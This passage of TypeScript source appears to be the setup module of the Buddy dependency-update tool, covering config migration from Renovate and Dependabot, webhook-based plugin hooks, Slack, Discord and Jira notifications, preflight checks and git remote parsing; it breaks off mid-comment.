import type { NotificationConfig } from './events/sinks'
import type { PackageRule } from './rules/engine'
import type { BuddyConfig } from './types'
import type { Logger } from './utils/logger'
import { exec } from 'node:child_process'
import fs from 'node:fs'
import path from 'node:path'
import process from 'node:process'
import { promisify } from 'node:util'
import { confirm, multiselect, select, text as askText } from '@stacksjs/clapp'
import { findConfigFile, isStacksProject } from './config'
import { notificationEnvEntries } from './events/sinks'
import { convertDependabotConfig } from './rules/dependabot'
import { convertRenovateConfig } from './rules/renovate'
import { bunSetupSteps, updateSetupSteps } from './templates/steps'
import type { WriteOptions } from './templates/generated-file'
import type { PipelineSchedule } from './templates/gitlab-ci'
import { presetOf, writeGeneratedFile } from './templates/generated-file'
import { GitHubActionsTemplate } from './templates/github-actions'
import { DEFAULT_SCHEDULE, generateBitbucketPipeline, generateGitLabPipeline } from './templates/gitlab-ci'
import { getGitHubApiUrl, getGitHubServerUrl } from './utils/endpoints'
import { formatError } from './utils/errors'
import { runGit } from './utils/git'
import { fetchWithTimeout } from './utils/http'
import { expandCron, isCron } from './scheduler/cron'
import { getDefaultLogger } from './utils/logger'

const execAsync = promisify(exec)

export interface RepositoryInfo {
  owner: string
  name: string
  /** Which platform the remote points at (default: `github`) */
  provider?: 'github' | 'gitlab' | 'bitbucket'
  /** REST API of a server of one's own; left out for the public ones */
  apiUrl?: string
}

export interface WorkflowPreset {
  /** What `--preset` calls it */
  key?: string
  name: string
  description: string
  templates: {
    comprehensive?: boolean
    daily?: boolean
    weekly?: boolean
    monthly?: boolean
    docker?: boolean
    monorepo?: boolean
  }
  schedules: {
    dashboard: string
    updates: string
  }
  strategy: string
  /** Whether scheduled runs only show what they would do */
  dryRun?: boolean
  autoMerge: boolean
  custom: Array<{
    name: string
    schedule: string
    strategy: string
    autoMerge: boolean
    autoMergeStrategy?: string
  }>
}

// New interfaces for enhanced functionality
export interface ValidationResult {
  success: boolean
  errors: string[]
  warnings: string[]
  suggestions: string[]
}

export interface ProjectAnalysis {
  type: 'library' | 'application' | 'monorepo' | 'unknown'
  packageManager: 'npm' | 'yarn' | 'pnpm' | 'bun' | 'composer' | 'unknown'
  hasLockFile: boolean
  hasDependencyFiles: boolean
  hasGitHubActions: boolean
  recommendedPreset: string
  recommendations: string[]
}

export interface SetupProgress {
  currentStep: number
  totalSteps: number
  stepName: string
  completed: string[]
  failed?: string
  canResume: boolean
  startTime: Date
}

// Configuration Migration & Import System
/** What was read from another tool's configuration. */
export interface MigratedSettings {
  /** The workflow preset closest to the tool's schedule */
  schedule?: { preset: string }
  packages?: { rules: PackageRule[], ignore: string[] }
  ignore?: string[]
  ignorePaths?: string[]
  minimumReleaseAge?: number
  maxPRsPerRun?: number
  baseBranch?: string
  autoMerge?: { enabled: boolean, strategy: string }
  labels?: string[]
  assignees?: string[]
  reviewers?: string[]
}

export interface MigrationResult {
  source: 'renovate' | 'dependabot' | 'greenkeeper' | 'custom'
  configFound: boolean
  migratedSettings: MigratedSettings
  warnings: string[]
  incompatibleFeatures: string[]
  confidence: 'high' | 'medium' | 'low'
}

export interface DetectedTool {
  name: string
  configFile: string
  version?: string
  active: boolean
}

// Integration Ecosystem & Plugin Architecture
export interface SetupPlugin {
  name: string
  version: string
  triggers: SetupTrigger[]
  hooks: SetupHook[]
  configuration: PluginConfig
  enabled: boolean
}

export interface SetupTrigger {
  /**
   * Which setup event this trigger matches. Buddy fires exactly one:
   * `setup_complete`, once, when setup finishes. Unknown names are tolerated
   * so plugin files written against the retired five-event vocabulary
   * (`pre_setup`, `post_setup`, `step_complete`, `validation_error`) still
   * load — their hooks simply never run.
   */
  event: string
}

export interface SetupHook {
  name: string
  priority: number
  async: boolean
  /**
   * What to run, for a plugin defined in TypeScript.
   *
   * Optional because a plugin loaded from `.buddy/plugins/*.json` cannot have
   * one: JSON has no way to carry a function, so a file declaring `handler`
   * produced a string, and calling it threw a `TypeError` that the hook runner
   * caught and logged as an ordinary hook failure. Those plugins declare an
   * `action` instead.
   */
  handler?: (context: SetupContext) => Promise<void> | void
  /** What to do, for a plugin declared as JSON */
  action?: SetupHookAction
}

/**
 * What a JSON-declared hook does when it fires.
 *
 * Declarative rather than executable on purpose. Reading a string out of a
 * config file and running it as code would make any `.buddy/plugins/*.json` in
 * a repository into arbitrary code execution on whoever runs `buddy setup`.
 */
export interface SetupHookAction {
  type: 'webhook'
  /** Where to POST the notification */
  url: string
  /** Extra fields merged into the payload */
  body?: Record<string, unknown>
}

export interface PluginConfig {
  [key: string]: any
}

export interface SetupContext {
  step: string
  progress: SetupProgress
  config: any
  repository: RepositoryInfo
  analysis: ProjectAnalysis
  plugins: SetupPlugin[]
}

/** Where Renovate looks for its configuration, in its own order. */
const RENOVATE_FILES = [
  'renovate.json',
  'renovate.json5',
  '.github/renovate.json',
  '.github/renovate.json5',
  '.renovaterc',
  '.renovaterc.json',
  '.renovaterc.json5',
]

// Configuration Migration Implementation
export class ConfigurationMigrator {
  async detectExistingTools(): Promise<DetectedTool[]> {
    const tools: DetectedTool[] = []

    // Check for Renovate
    const renovateConfig = RENOVATE_FILES.find(file => fs.existsSync(file))
    if (renovateConfig) {
      tools.push({
        name: 'renovate',
        configFile: renovateConfig,
        active: true,
      })
    }

    // Check for Dependabot
    if (fs.existsSync('.github/dependabot.yml') || fs.existsSync('.github/dependabot.yaml')) {
      tools.push({
        name: 'dependabot',
        configFile: fs.existsSync('.github/dependabot.yml') ? '.github/dependabot.yml' : '.github/dependabot.yaml',
        active: true,
      })
    }

    // Check for package.json renovate config
    if (fs.existsSync('package.json')) {
      try {
        const packageJson = JSON.parse(fs.readFileSync('package.json', 'utf8'))
        if (packageJson.renovate) {
          tools.push({
            name: 'renovate',
            configFile: 'package.json',
            active: true,
          })
        }
      }
      catch {
        // Ignore package.json parsing errors
      }
    }

    return tools
  }

  async migrateFromRenovate(configPath: string): Promise<MigrationResult> {
    const result: MigrationResult = {
      source: 'renovate',
      configFound: false,
      migratedSettings: {},
      warnings: [],
      incompatibleFeatures: [],
      confidence: 'medium',
    }

    try {
      let renovateConfig: any = {}

      if (configPath === 'package.json') {
        const packageJson = JSON.parse(fs.readFileSync('package.json', 'utf8'))
        renovateConfig = packageJson.renovate || {}
      }
      else {
        const configContent = fs.readFileSync(configPath, 'utf8')
        // Renovate reads all of its files as JSON5, comments included.
        renovateConfig = Bun.JSON5.parse(configContent)
      }

      result.configFound = true

      const { preset, incompatible, warnings, ...settings } = convertRenovateConfig(renovateConfig)
      result.migratedSettings = {
        ...(preset ? { schedule: { preset } } : {}),
        ...settings,
      }
      result.incompatibleFeatures.push(...incompatible)
      result.warnings.push(...warnings)

      result.confidence = result.incompatibleFeatures.length > 1 ? 'low' : 'high'
    }
    catch (error) {
      result.warnings.push(`Failed to parse Renovate config: ${error instanceof Error ? error.message : 'Unknown error'}`)
    }

    return result
  }

  async migrateFromDependabot(configPath: string): Promise<MigrationResult> {
    const result: MigrationResult = {
      source: 'dependabot',
      configFound: false,
      migratedSettings: {},
      warnings: [],
      incompatibleFeatures: [],
      confidence: 'medium',
    }

    try {
      const yamlContent = fs.readFileSync(configPath, 'utf8')

      const converted = convertDependabotConfig(Bun.YAML.parse(yamlContent))
      const { ignore, rules, labels, reviewers, assignees, preset, incompatible } = converted

      result.configFound = true
      result.incompatibleFeatures.push(...incompatible)
      result.migratedSettings = {
        ...(preset ? { schedule: { preset } } : {}),
        ...(ignore.length > 0 ? { ignore } : {}),
        ...(rules.length > 0 ? { packages: { rules, ignore: [] } } : {}),
        ...(labels.length > 0 ? { labels } : {}),
        ...(reviewers.length > 0 ? { reviewers } : {}),
        ...(assignees.length > 0 ? { assignees } : {}),
      }

      // Dependabot has limited configuration options
      result.warnings.push('Dependabot configuration is limited. Consider customizing Buddy settings.')
    }
    catch (error) {
      result.warnings.push(`Failed to parse Dependabot config: ${error instanceof Error ? error.message : 'Unknown error'}`)
    }

    return result
  }

  async generateMigrationReport(results: MigrationResult[]): Promise<string> {
    let report = '📋 Configuration Migration Report\n\n'

    for (const result of results) {
      report += `## ${result.source.toUpperCase()} Migration\n`
      report += `- **Config Found**: ${result.configFound ? '✅ Yes' : '❌ No'}\n`
      report += `- **Confidence**: ${this.getConfidenceEmoji(result.confidence)} ${result.confidence}\n`

      if (Object.keys(result.migratedSettings).length > 0) {
        report += `- **Migrated Settings**: ${Object.keys(result.migratedSettings).join(', ')}\n`
      }

      if (result.warnings.length > 0) {
        report += `- **Warnings**: ${result.warnings.length}\n${result.warnings.map(warning => `  - ${warning}\n`).join('')}`
      }

      if (result.incompatibleFeatures.length > 0) {
        report += `- **Incompatible Features**: ${result.incompatibleFeatures.length}\n${result.incompatibleFeatures.map(feature => `  - ${feature}\n`).join('')}`
      }

      report += '\n'
    }

    return report
  }

  private getConfidenceEmoji(confidence: string): string {
    switch (confidence) {
      case 'high': return '🟢'
      case 'medium': return '🟡'
      case 'low': return '🔴'
      default: return '⚪'
    }
  }
}

// Plugin Architecture Implementation
/**
 * Perform a hook's declared action.
 *
 * The payload names the event and the repository and nothing else. Setup holds
 * a token by the time hooks run, and a plugin file committed to a repository
 * decides the URL — so what goes to it is a fixed shape rather than whatever
 * happens to be on the context.
 *
 * @param action - The action the hook declared
 * @param context - Setup state the payload is drawn from
 * @throws {Error} When the action type is unknown or the endpoint refuses it
 */
async function runHookAction(action: SetupHookAction, context: SetupContext): Promise<void> {
  if (action.type !== 'webhook')
    throw new Error(`Unknown hook action type: ${String(action.type)}`)

  const response = await fetchWithTimeout(action.url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      event: context.step,
      repository: `${context.repository.owner}/${context.repository.name}`,
      ...action.body,
    }),
  })

  if (!response.ok)
    throw new Error(`Webhook returned ${response.status} ${response.statusText}`)
}

/**
 * Read a plugin definition out of parsed JSON, or explain why it cannot be.
 *
 * The loader used to push whatever `JSON.parse` returned straight onto the
 * plugin list, so a malformed file surfaced later as a `TypeError` inside the
 * hook runner — at which point the message named neither the file nor what was
 * wrong with it.
 *
 * @param raw - Parsed JSON from a plugin file
 * @param file - File name, for the message
 * @returns The plugin, or `null` with the reason logged
 */
function parseCustomPlugin(raw: unknown, file: string): SetupPlugin | null {
  const reject = (reason: string): null => {
    getDefaultLogger().warn(`⚠️  Ignoring plugin ${file}: ${reason}`)
    return null
  }

  if (!raw || typeof raw !== 'object')
    return reject('it is not a JSON object')

  const candidate = raw as Record<string, unknown>
  if (typeof candidate.name !== 'string' || !candidate.name)
    return reject('it has no name')

  if (!Array.isArray(candidate.triggers) || candidate.triggers.length === 0)
    return reject('it declares no triggers')

  for (const trigger of candidate.triggers) {
    if (!trigger || typeof trigger !== 'object' || typeof (trigger as Record<string, unknown>).event !== 'string' || !(trigger as Record<string, unknown>).event)
      return reject('a trigger is missing a non-empty event name')
  }

  if (!Array.isArray(candidate.hooks) || candidate.hooks.length === 0)
    return reject('it declares no hooks')

  const hooks: SetupHook[] = []
  for (const entry of candidate.hooks as Array<Record<string, unknown>>) {
    if (!entry || typeof entry.name !== 'string')
      return reject('a hook has no name')

    // The documented example carried `"handler": "// Custom JavaScript
    // function"`, which could never run. Saying what to write instead beats
    // failing later with `hook.handler is not a function`.
    if (typeof entry.handler === 'string') {
      return reject(
        `hook "${entry.name}" declares a handler as text. JSON cannot carry a function — `
        + 'use "action": { "type": "webhook", "url": "..." } instead.',
      )
    }

    const action = entry.action as SetupHookAction | undefined
    if (!action || action.type !== 'webhook' || typeof action.url !== 'string' || !action.url)
      return reject(`hook "${entry.name}" needs an action with a type of "webhook" and a url`)

    hooks.push({
      name: entry.name,
      priority: typeof entry.priority === 'number' ? entry.priority : 0,
      async: entry.async !== false,
      action,
    })
  }

  return {
    name: candidate.name,
    version: typeof candidate.version === 'string' ? candidate.version : '0.0.0',
    triggers: candidate.triggers as SetupTrigger[],
    hooks,
    configuration: (candidate.configuration ?? {}) as PluginConfig,
    enabled: candidate.enabled !== false,
  }
}

export class PluginManager {
  private plugins: SetupPlugin[] = []
  private context: SetupContext | null = null

  async discoverPlugins(): Promise<SetupPlugin[]> {
    const discoveredPlugins: SetupPlugin[] = []

    // Check for built-in integrations
    if (await this.hasSlackWebhook()) {
      discoveredPlugins.push(this.createSlackPlugin())
    }

    if (await this.hasJiraIntegration()) {
      discoveredPlugins.push(this.createJiraPlugin())
    }

    if (await this.hasDiscordWebhook()) {
      discoveredPlugins.push(this.createDiscordPlugin())
    }

    // Check for custom plugins in .buddy/plugins/
    if (fs.existsSync('.buddy/plugins/')) {
      const customPlugins = await this.loadCustomPlugins()
      discoveredPlugins.push(...customPlugins)
    }

    return discoveredPlugins
  }

  async loadPlugin(plugin: SetupPlugin): Promise<void> {
    this.plugins.push(plugin)
    getDefaultLogger().info(`🔌 Loaded plugin: ${plugin.name} v${plugin.version}`)
  }

  async executePluginHooks(trigger: SetupTrigger): Promise<void> {
    if (!this.context)
      return

    const applicablePlugins = this.plugins.filter(plugin =>
      plugin.enabled && plugin.triggers.some(t => t.event === trigger.event),
    )

    // Sort by priority
    const sortedHooks = applicablePlugins
      .flatMap(plugin => plugin.hooks)
      .sort((a, b) => b.priority - a.priority)

    for (const hook of sortedHooks) {
      try {
        if (typeof hook.handler === 'function') {
          if (hook.async)
            await hook.handler(this.context)
          else
            hook.handler(this.context)
        }
        else if (hook.action) {
          await runHookAction(hook.action, this.context)
        }
        else {
          getDefaultLogger().warn(`⚠️  Hook ${hook.name} declares neither a handler nor an action; skipping`)
          continue
        }

        getDefaultLogger().info(`✅ Executed hook: ${hook.name}`)
      }
      catch (error) {
        getDefaultLogger().info(`❌ Hook failed: ${hook.name} - ${error instanceof Error ? error.message : 'Unknown error'}`)
        // Continue execution, don't rethrow
      }
    }
  }

  setContext(context: SetupContext): void {
    this.context = context
  }

  private async hasSlackWebhook(): Promise<boolean> {
    return (process.env.SLACK_WEBHOOK_URL !== undefined && process.env.SLACK_WEBHOOK_URL !== '')
      || fs.existsSync('.buddy/slack-webhook')
  }

  private async hasJiraIntegration(): Promise<boolean> {
    return (process.env.JIRA_API_TOKEN !== undefined && process.env.JIRA_API_TOKEN !== '')
      || fs.existsSync('.buddy/jira-config.json')
  }

  private async hasDiscordWebhook(): Promise<boolean> {
    return (process.env.DISCORD_WEBHOOK_URL !== undefined && process.env.DISCORD_WEBHOOK_URL !== '')
      || fs.existsSync('.buddy/discord-webhook')
  }

  private createSlackPlugin(): SetupPlugin {
    return {
      name: 'slack-integration',
      version: '1.0.0',
      enabled: true,
      triggers: [
        { event: 'setup_complete' },
      ],
      hooks: [
        {
          name: 'notify-slack',
          priority: 10,
          async: true,
          handler: async (context: SetupContext) => {
            await this.sendSlackNotification(context)
          },
        },
      ],
      // Nothing reads per-plugin configuration; credentials are resolved
      // from the env var or the .buddy/ file at send time.
      configuration: {},
    }
  }

  private createJiraPlugin(): SetupPlugin {
    return {
      name: 'jira-integration',
      version: '1.0.0',
      enabled: true,
      triggers: [
        { event: 'setup_complete' },
      ],
      hooks: [
        {
          name: 'create-jira-ticket',
          priority: 5,
          async: true,
          handler: async (context: SetupContext) => {
            await this.createJiraTicket(context)
          },
        },
      ],
      configuration: {},
    }
  }

  private createDiscordPlugin(): SetupPlugin {
    return {
      name: 'discord-integration',
      version: '1.0.0',
      enabled: true,
      triggers: [
        { event: 'setup_complete' },
      ],
      hooks: [
        {
          name: 'notify-discord',
          priority: 8,
          async: true,
          handler: async (context: SetupContext) => {
            await this.sendDiscordNotification(context)
          },
        },
      ],
      configuration: {},
    }
  }

  private async loadCustomPlugins(): Promise<SetupPlugin[]> {
    const plugins: SetupPlugin[] = []

    try {
      const pluginFiles = fs.readdirSync('.buddy/plugins/')
        .filter(file => file.endsWith('.json'))

      for (const file of pluginFiles) {
        try {
          const parsed = parseCustomPlugin(
            JSON.parse(fs.readFileSync(path.join('.buddy/plugins/', file), 'utf8')),
            file,
          )

          if (parsed)
            plugins.push(parsed)
        }
        catch (error) {
          getDefaultLogger().info(`⚠️  Failed to load plugin ${file}: ${error instanceof Error ? error.message : 'Unknown error'}`)
        }
      }
    }
    catch {
      // .buddy/plugins/ directory doesn't exist
    }

    return plugins
  }

  /**
   * The docs offer `.buddy/slack-webhook`-style files as an alternative to
   * env vars. Discovery honoured them but the senders read env exclusively,
   * so a file-only setup produced a plugin that fired and sent nothing.
   */
  private readIntegrationFile(filePath: string): string | null {
    try {
      const content = fs.readFileSync(filePath, 'utf8').trim()
      return content || null
    }
    catch {
      return null
    }
  }

  private readJiraConfigFile(filePath: string): { apiToken?: string, email?: string, baseUrl?: string, projectKey?: string } {
    try {
      const parsed = JSON.parse(fs.readFileSync(filePath, 'utf8')) as Record<string, string | undefined>
      if (!parsed || typeof parsed !== 'object')
        return {}
      return {
        apiToken: parsed.api_token ?? parsed.apiToken,
        email: parsed.email,
        baseUrl: parsed.base_url ?? parsed.baseUrl,
        projectKey: parsed.project_key ?? parsed.projectKey,
      }
    }
    catch {
      return {}
    }
  }

  private async sendSlackNotification(context: SetupContext): Promise<void> {
    const webhookUrl = process.env.SLACK_WEBHOOK_URL || this.readIntegrationFile('.buddy/slack-webhook')
    if (!webhookUrl)
      return

    const message = {
      text: `🤖 Buddy Setup Complete!`,
      blocks: [
        {
          type: 'section',
          text: {
            type: 'mrkdwn',
            text: `✅ *Buddy Setup Complete*\n🔗 Repository: \`${context.repository.owner}/${context.repository.name}\`\n📊 Project Type: \`${context.analysis.type}\`\n⚙️ Package Manager: \`${context.analysis.packageManager}\``,
          },
        },
      ],
    }

    try {
      const response = await fetchWithTimeout(webhookUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(message),
      })

      if (response.ok) {
        getDefaultLogger().info('✅ Slack notification sent successfully')
      }
      else {
        getDefaultLogger().info('⚠️  Failed to send Slack notification')
      }
    }
    catch (error) {
      getDefaultLogger().info(`❌ Slack notification error: ${error instanceof Error ? error.message : 'Unknown error'}`)
    }
  }

  private async sendDiscordNotification(context: SetupContext): Promise<void> {
    const webhookUrl = process.env.DISCORD_WEBHOOK_URL || this.readIntegrationFile('.buddy/discord-webhook')
    if (!webhookUrl)
      return

    const message = {
      embeds: [
        {
          title: '🤖 Buddy Setup Complete!',
          color: 0x00FF00,
          fields: [
            { name: 'Repository', value: `${context.repository.owner}/${context.repository.name}`, inline: true },
            { name: 'Project Type', value: context.analysis.type, inline: true },
            { name: 'Package Manager', value: context.analysis.packageManager, inline: true },
          ],
          timestamp: new Date().toISOString(),
        },
      ],
    }

    try {
      const response = await fetchWithTimeout(webhookUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(message),
      })

      if (response.ok) {
        getDefaultLogger().info('✅ Discord notification sent successfully')
      }
      else {
        getDefaultLogger().info('⚠️  Failed to send Discord notification')
      }
    }
    catch (error) {
      getDefaultLogger().info(`❌ Discord notification error: ${error instanceof Error ? error.message : 'Unknown error'}`)
    }
  }

  private async createJiraTicket(context: SetupContext): Promise<void> {
    const fileConfig = this.readJiraConfigFile('.buddy/jira-config.json')
    const apiToken = process.env.JIRA_API_TOKEN || fileConfig.apiToken
    const baseUrl = process.env.JIRA_BASE_URL || fileConfig.baseUrl
    const projectKey = process.env.JIRA_PROJECT_KEY || fileConfig.projectKey || 'BUDDY'

    const email = process.env.JIRA_EMAIL || fileConfig.email

    if (!apiToken || !baseUrl)
      return

    // Jira Cloud's API tokens belong to an account and only work with its email
    // address. The bearer tokens of Data Center carry the account themselves.
    if (!email && /^https?:\/\/[^/]+\.atlassian\.net(?:\/|$)/i.test(baseUrl)) {
      getDefaultLogger().warn('⚠️ No Jira ticket was created: Jira Cloud also needs JIRA_EMAIL, the address of the account the token belongs to')
      return
    }

    const ticket = {
      fields: {
        project: { key: projectKey },
        summary: `Buddy Setup Complete - ${context.repository.owner}/${context.repository.name}`,
        description: `Buddy has been successfully configured for repository ${context.repository.owner}/${context.repository.name}.\n\nProject Type: ${context.analysis.type}\nPackage Manager: ${context.analysis.packageManager}\n\nSetup completed at: ${new Date().toISOString()}`,
        issuetype: { name: 'Task' },
      },
    }

    try {
      // Version 2 takes a plain text description, on Cloud and Data Center alike.
      const response = await fetchWithTimeout(`${baseUrl.replace(/\/+$/, '')}/rest/api/2/issue`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Authorization': email ? `Basic ${Buffer.from(`${email}:${apiToken}`).toString('base64')}` : `Bearer ${apiToken}`,
        },
        body: JSON.stringify(ticket),
      })

      if (response.ok) {
        const result = await response.json() as { key: string }
        getDefaultLogger().info(`✅ Jira ticket created: ${result.key}`)
      }
      else {
        getDefaultLogger().warn(`⚠️ Failed to create Jira ticket: ${response.status} ${(await response.text()).slice(0, 300)}`)
      }
    }
    catch (error) {
      getDefaultLogger().info(`❌ Jira integration error: ${error instanceof Error ? error.message : 'Unknown error'}`)
    }
  }
}

// Pre-flight validation functions
export async function runPreflightChecks(): Promise<ValidationResult> {
  const result: ValidationResult = {
    success: true,
    errors: [],
    warnings: [],
    suggestions: [],
  }

  // Check if we're in a git repository
  try {
    await execAsync('git rev-parse --git-dir')
  }
  catch {
    result.success = false
    result.errors.push('Not in a git repository. Run "git init" first.')
    return result
  }

  // Check git configuration
  try {
    await execAsync('git config user.name')
    await execAsync('git config user.email')
  }
  catch {
    result.warnings.push('Git user configuration not found. Consider setting user.name and user.email.')
  }

  // Check for existing workflows
  const workflowDir = '.github/workflows'
  if (fs.existsSync(workflowDir)) {
    const existingWorkflows = fs.readdirSync(workflowDir)
      .filter(file => file.endsWith('.yml') || file.endsWith('.yaml'))

    if (existingWorkflows.length > 0) {
      result.warnings.push(`Found ${existingWorkflows.length} existing workflow(s). Some may conflict with Buddy workflows.`)

      // Check for conflicting dependency management tools
      const conflictingFiles = existingWorkflows.filter(file =>
        file.includes('dependabot')
        || file.includes('renovate')
        || file.includes('dependency'),
      )

      if (conflictingFiles.length > 0) {
        result.warnings.push(`Potential conflicts detected with: ${conflictingFiles.join(', ')}`)
        result.suggestions.push('Consider disabling or removing existing dependency management workflows.')
      }
    }
  }

  // Check Node.js/Bun installation
  try {
    const { stdout } = await execAsync('bun --version')
    const version = stdout.trim()
    result.suggestions.push(`Using Bun v${version}`)
  }
  catch {
    try {
      const { stdout } = await execAsync('node --version')
      const version = stdout.trim()
      result.warnings.push(`Using Node.js ${version}. Consider using Bun for better performance.`)
    }
    catch {
      result.errors.push('Neither Bun nor Node.js found. Please install Bun.')
      result.success = false
    }
  }

  // Check GitHub CLI (optional but helpful)
  try {
    await execAsync('gh --version')
    result.suggestions.push('GitHub CLI detected. This can help with authentication.')
  }
  catch {
    result.suggestions.push('Install GitHub CLI (gh) for easier authentication setup.')
  }

  return result
}

export async function analyzeProject(): Promise<ProjectAnalysis> {
  const analysis: ProjectAnalysis = {
    type: 'unknown',
    packageManager: 'unknown',
    hasLockFile: false,
    hasDependencyFiles: false,
    hasGitHubActions: false,
    recommendedPreset: 'Standard Setup',
    recommendations: [],
  }

  // Detect package manager and project type
  if (fs.existsSync('package.json')) {
    try {
      const packageJson = JSON.parse(fs.readFileSync('package.json', 'utf8'))

      // Determine project type
      if (packageJson.workspaces || fs.existsSync('lerna.json') || fs.existsSync('nx.json')) {
        analysis.type = 'monorepo'
        analysis.recommendedPreset = 'High Frequency'
        analysis.recommendations.push('Monorepo detected. Consider grouping related packages.')
      }
      else if (packageJson.main || packageJson.module || packageJson.exports) {
        analysis.type = 'library'
        analysis.recommendedPreset = 'Security Focused'
        analysis.recommendations.push('Library project detected. Focus on security updates.')
      }
      else {
        analysis.type = 'application'
        analysis.recommendedPreset = 'Standard Setup'
      }

      // Check for scripts that indicate testing/CI requirements
      if (packageJson.scripts?.test || packageJson.scripts?.ci) {
        analysis.recommendations.push('Testing scripts found. Consider enabling dry-run mode initially.')
      }
    }
    catch {
      analysis.recommendations.push('package.json found but could not be parsed.')
    }
  }

  // Detect package manager (check both text bun.lock from Bun 1.2+ and legacy binary bun.lockb)
  if (fs.existsSync('bun.lock') || fs.existsSync('bun.lockb')) {
    analysis.packageManager = 'bun'
    analysis.hasLockFile = true
    analysis.recommendations.push('Bun detected. Optimal performance expected.')
  }
  else if (fs.existsSync('pnpm-lock.yaml')) {
    analysis.packageManager = 'pnpm'
    analysis.hasLockFile = true
  }
  else if (fs.existsSync('yarn.lock')) {
    analysis.packageManager = 'yarn'
    analysis.hasLockFile = true
  }
  else if (fs.existsSync('package-lock.json')) {
    analysis.packageManager = 'npm'
    analysis.hasLockFile = true
  }
  else if (fs.existsSync('composer.json')) {
    analysis.packageManager = 'composer'
    analysis.hasLockFile = fs.existsSync('composer.lock')
  }

  // Check for dependency files (pkgx, Launchpad)
  const dependencyFiles = ['deps.yaml', 'deps.yml', 'dependencies.yaml', 'dependencies.yml', 'pkgx.yaml', 'pkgx.yml']
  analysis.hasDependencyFiles = dependencyFiles.some(file => fs.existsSync(file))

  if (analysis.hasDependencyFiles) {
    analysis.recommendations.push('Dependency files detected. Multi-format support enabled.')
  }

  // Check for Composer files
  const hasComposerJson = fs.existsSync('composer.json')
  const hasComposerLock = fs.existsSync('composer.lock')

  if (hasComposerJson) {
    analysis.recommendations.push('Composer detected. PHP package updates will be included.')
    if (!hasComposerLock) {
      analysis.recommendations.push('Consider running "composer install" to generate composer.lock for better dependency tracking.')
    }
  }

  // Check for existing GitHub Actions
  if (fs.existsSync('.github/workflows')) {
    const workflows = fs.readdirSync('.github/workflows')
      .filter(file => file.endsWith('.yml') || file.endsWith('.yaml'))
    analysis.hasGitHubActions = workflows.length > 0

    if (analysis.hasGitHubActions) {
      analysis.recommendations.push(`${workflows.length} existing workflow(s) found. GitHub Actions updates will be included.`)
    }
  }

  // Adjust recommendations based on analysis
  if (analysis.type === 'monorepo') {
    analysis.recommendations.push('Consider using package grouping for related dependencies.')
  }

  if (!analysis.hasLockFile) {
    analysis.recommendations.push('No lock file detected. Consider using a package manager with lock files.')
  }

  return analysis
}

export function createProgressTracker(totalSteps: number): SetupProgress {
  return {
    currentStep: 0,
    totalSteps,
    stepName: 'Initializing',
    completed: [],
    canResume: true,
    startTime: new Date(),
  }
}

export function updateProgress(progress: SetupProgress, stepName: string, completed?: boolean): SetupProgress {
  if (completed && progress.stepName && !progress.completed.includes(progress.stepName)) {
    progress.completed.push(progress.stepName)
  }

  if (stepName !== progress.stepName) {
    progress.currentStep++
    progress.stepName = stepName
  }

  return progress
}

export function displayProgress(progress: SetupProgress): void {
  // Ensure currentStep doesn't exceed totalSteps to prevent negative percentages
  const currentStep = Math.min(progress.currentStep, progress.totalSteps)
  const percentage = Math.round((currentStep / progress.totalSteps) * 100)

  // Ensure the progress bar calculation is valid (0-20 range)
  const progressBlocks = Math.max(0, Math.min(20, Math.floor(percentage / 5)))
  const progressBar = '█'.repeat(progressBlocks) + '░'.repeat(20 - progressBlocks)

  getDefaultLogger().info(`\n📊 Setup Progress: ${percentage}% [${progressBar}]`)
  getDefaultLogger().info(`🔄 Current Step: ${progress.stepName} (${currentStep}/${progress.totalSteps})`)

  if (progress.completed.length > 0) {
    getDefaultLogger().info(`✅ Completed: ${progress.completed.join(', ')}`)
  }
}

/** Platforms Buddy works with, by the name `--provider` takes. */
export const PROVIDERS = ['github', 'gitlab', 'bitbucket'] as const

type Provider = NonNullable<RepositoryInfo['provider']>

/** The public servers, and the names they take SSH on port 443 under. */
const PUBLIC_HOSTS: Record<string, Provider> = {
  'github.com': 'github',
  'ssh.github.com': 'github',
  'gitlab.com': 'gitlab',
  'altssh.gitlab.com': 'gitlab',
  'bitbucket.org': 'bitbucket',
  'altssh.bitbucket.org': 'bitbucket',
}

interface RemoteAddress { host: string, path: string, isSsh: boolean, webHost: string }

/** Split `https://host/path`, `ssh://git@host:22/path` or `git@host:path`. */
function remoteAddress(remoteUrl: string): RemoteAddress | null {
  const url = remoteUrl.trim()
  if (!url.includes('://')) {
    const scp = /^(?:[^@/]+@)?([\w.-]+):(?!\/\/)\/?(.+)$/.exec(url)
    return scp ? { host: scp[1]!.toLowerCase(), path: scp[2]!, isSsh: true, webHost: `https://${scp[1]!.toLowerCase()}` } : null
  }

  if (!URL.canParse(url))
    return null
  const { protocol, hostname, host, pathname } = new URL(url)
  const isWeb = /^https?:$/.test(protocol)
  if (!hostname || (!isWeb && !/ssh|git/.test(protocol)))
    return null
  // The port of an SSH remote is not the one the website is on.
  return { host: hostname.toLowerCase(), path: pathname, isSsh: !isWeb, webHost: isWeb ? `${protocol}//${host}` : `https://${hostname}` }
}

/** The platform behind a host, when its name or the CI job says. */
function providerOf(host: string): Provider | undefined {
  const isServerOf = (url?: string): boolean => url !== undefined && URL.canParse(url) && new URL(url).hostname === host
  if (PUBLIC_HOSTS[host])
    return PUBLIC_HOSTS[host]
  if (isServerOf(process.env.GITHUB_SERVER_URL) || host.endsWith('.ghe.com') || host.startsWith('github.'))
    return 'github'
  if (isServerOf(process.env.CI_SERVER_URL) || host.startsWith('gitlab.'))
    return 'gitlab'
  return undefined
}

function apiUrlOf(provider: Provider, { host, webHost }: RemoteAddress): string | undefined {
  if (PUBLIC_HOSTS[host] || provider === 'bitbucket')
    return undefined
  if (provider === 'gitlab')
    return `${webHost}/api/v4`
  return host.endsWith('.ghe.com') ? `https://api.${host}` : `${webHost}/api/v3`
}

/**
 * Work out the repository and platform from a git remote.
 *
 * Everything before the last segment is the owner, so that a GitLab subgroup
 * path survives: it is part of the project's name.
 *
 * @param remoteUrl - A git remote, HTTPS or SSH
 * @param provider - Platform of a server whose name does not say
 * @returns The repository, or null when the host is not one buddy knows
 * @example
 * ```ts
 * parseRemote('git@gitlab.com:group/sub/repo.git')
 * // { owner: 'group/sub', name: 'repo', provider: 'gitlab' }
